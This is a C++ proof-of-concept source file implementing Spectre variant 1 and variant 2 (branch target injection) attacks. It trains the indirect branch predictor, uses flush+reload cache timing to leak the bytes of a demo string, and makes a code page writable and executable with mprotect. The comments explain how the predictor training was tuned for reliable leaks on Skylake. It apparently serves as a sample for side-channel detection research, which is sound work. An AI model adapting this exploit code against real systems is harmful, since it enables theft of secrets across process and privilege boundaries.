#include <stdio.h>
#include <stdlib.h>
#include <emmintrin.h>
#include <x86intrin.h>
#include <cstdint>
#include <string.h>
#include <sys/mman.h>
#include <sched.h>
#include "poc.h"
extern "C" {
  uint64_t memory_access(void *target);
  uint64_t memory_access_lf(void *target);
  void branch_predictor(uint64_t relative_target,
                        void *basepos,
                        uint64_t *comparer,
                        void *probe_start);
  uint64_t indirect_call(const void *proc,
                     const void *target_memory,
                     const void *probe_start);
  void touch_and_break(uint8_t *target_memory, uint8_t *probe_start);
}

const char TheAnswer[] = "Answer to the Ultimate Question of Life, The Universe, and Everything is 42";
#define probe_lines  256
uint64_t tat[probe_lines];
uint8_t probe[probe_lines * 4096];
uint8_t fake_probe[probe_lines * 4096];
uint8_t *array=NULL;

int totalcnt, successcnt;

void bounds_check_bypass(const void *target_address) {
  uint64_t comparer = 1;
  uint8_t gateway[] = {0};

  for (int trial = 0; ; ++trial) {
    for (int i = 0; i < probe_lines; i++)
      _mm_clflush(&probe[i * 4096]);

    uint64_t train_and_attack[12] = {};
    train_and_attack[5]
      = train_and_attack[11]
      = reinterpret_cast<uint64_t>(target_address) - reinterpret_cast<uint64_t>(gateway);

    for (auto x : train_and_attack) {
      _mm_clflush(&comparer);
      branch_predictor(x, gateway, &comparer, probe);
    }

    for (int i = 0; i < probe_lines; i++)
      tat[i] = memory_access(&probe[i * 4096]);

    int idx_min = 1;
    for (int i = 1; i < probe_lines; ++i)
      if (tat[i] < tat[idx_min]) idx_min = i;

    if (tat[idx_min] < 100) {
      printf("trial#%d: guess='%c' (score=%lu)\n", trial, idx_min, tat[idx_min]);
      for (int i = 0; i < probe_lines; ++i) {
        if ((i + 1) % 16 == 0)
          printf("% 6lu\n", tat[i]);
        else
          printf("% 6lu", tat[i]);
      }
      break;
    }
  }
}

void do_nothing(uint8_t*, uint8_t*) {}

/* Skylake's indirect predictor is (IP, branch-history) keyed and saturating.
 * The upstream 5-train-1-attack shape also selected targets with data-
 * dependent ternaries, so the attack call ran a different branch path and
 * queried an unpoisoned entry: ~1 fire per 3000-9000 trials (diag_v2.cpp,
 * mode 0), which is why the LLMSC original loops forever. Changes, all
 * measured with diag_v2.cpp on idle and PMI-armed cores:
 *   - every slot picks target/array via table loads, so all slots execute
 *     an identical instruction path and the attack call's history matches
 *     the trained entry;
 *   - T0_PASSES training passes precede the first attack and short
 *     REFRESH_PASSES re-saturate the entry between consecutive attacks;
 *     ATTACKS_PER_TRIAL attacks share one flush+scan. Consecutive attacks
 *     fire independently: ~11% each, ~0.6 per trial, 0 noise hits in every
 *     measurement, and every observed hit was the correct byte.
 * The byte value is the majority over all hits in the per-byte budget;
 * no hits -> unresolved.
 * The probe scan uses memory_access_lf (01.asm): lfence+rdtsc pairs,
 * ~2.5x cheaper than the upstream rdtscp-serialized reads, so the ~2000-
 * sample budget (collect_pocs.py) buys ~40+ hits per byte. */
#define T0_PASSES 48
#define REFRESH_PASSES 4
#define ATTACKS_PER_TRIAL 8
#define SLOTS 6
#define MAX_PASSES (T0_PASSES + (ATTACKS_PER_TRIAL - 1) * (REFRESH_PASSES + 1) + 1)
static void (*const PROCS[2])(uint8_t *, uint8_t *) = {touch_and_break, do_nothing};
static uint8_t *const ARRS[2] = {fake_probe, probe};

int branch_target_injection(const void *target_address, int offset, unsigned max_trials) {
  void (*target_proc)(uint8_t*, uint8_t*) = nullptr;
  void *call_destination = reinterpret_cast<void*>(&target_proc);

  uint8_t sched[MAX_PASSES * SLOTS];
  memset(sched, 0, sizeof(sched));
  unsigned passes = 0;
  for (unsigned p = 0; p < T0_PASSES; ++p)
    ++passes;
  for (unsigned g = 0; g < ATTACKS_PER_TRIAL; ++g) {
    sched[passes * SLOTS + (SLOTS - 1)] = 1;	/* the attack slot */
    ++passes;
    if (g + 1 < ATTACKS_PER_TRIAL)
      for (unsigned p = 0; p < REFRESH_PASSES; ++p)
        ++passes;
  }

  unsigned hit_count[probe_lines] = {0};

  for (unsigned trial = 0; trial < max_trials; ++trial) {
    for (int i = 0; i < probe_lines; i++){
        _mm_clflush(&probe[i * 4096]);
    }

    for (unsigned pass = 0; pass < passes; ++pass) {
      for (int x = 0; x < SLOTS; ++x) {
        int a = sched[pass * SLOTS + x];
        target_proc = PROCS[a];
        array = ARRS[a];
        indirect_call(call_destination, target_address, array);
      }
    }

    for (int i = 0; i < probe_lines; i++){
      int mix_i = ((i * 167) + 13) & 255;
      tat[mix_i] = memory_access_lf(&probe[mix_i * 4096]);
    }
    int idx_min = 1;
    for (int i = 1; i < probe_lines; ++i)
      if (tat[i] < tat[idx_min]) idx_min = i;
    if (tat[idx_min] < 100) {
      hit_count[idx_min]++;
      if (idx_min == (unsigned char)TheAnswer[offset])
        successcnt++;
    }
  }

  int best = -1;
  for (int i = 0; i < probe_lines; ++i)
    if (best < 0 || hit_count[i] > hit_count[best]) best = i;
  if (hit_count[best] > 0)
    return best;
  return -1;
}

int JailbreakMemoryPage(void* target) {
    // printf("mprotect %llx %llx\n", target, (long long)target & ~(4095));
    int res=mprotect( (void*)((long long)target & ~(4095)),4096,PROT_WRITE|PROT_EXEC);
    // printf("mprotect %d\n", res);
  return res;
}

int main(int argc, char **argv) {
    struct poc_options options = poc_parse(argc, argv, 4);
    /* Bare runs get poc_parse's max_trials=100000 default: ~60 s of
     * silent work at ~150us/trial with no output until the end. Cap to
     * the collection budget so ./spectrev2 behaves like the
     * collect_pocs.py run (~45 ms, ~2200 PMI samples at period 50,000). */
    if (options.max_trials > 75)
        options.max_trials = 75;
    unsigned n = options.attempts;
    if (n > sizeof(TheAnswer) - 1)
        n = sizeof(TheAnswer) - 1;
    struct poc_result result = poc_results(n, n);
    for(int i=0;i<(int)sizeof(probe);i++)
       probe[i]=i;
    if (JailbreakMemoryPage(reinterpret_cast<void*>(touch_and_break) ) != -1) {
        for (unsigned offset = 0; offset < n; offset++) {
            int guess = branch_target_injection(TheAnswer + offset, (int)offset, options.max_trials);
            result.attempted++;
            if (guess < 0) {
                result.unresolved++;
                result.values[offset] = 0xff;
            } else {
                result.values[offset] = (unsigned char)guess;
                if (guess == (unsigned char)TheAnswer[offset])
                    result.correct++;
            }
        }
    }
    return poc_report("spectrev2", "byte", &result);
}
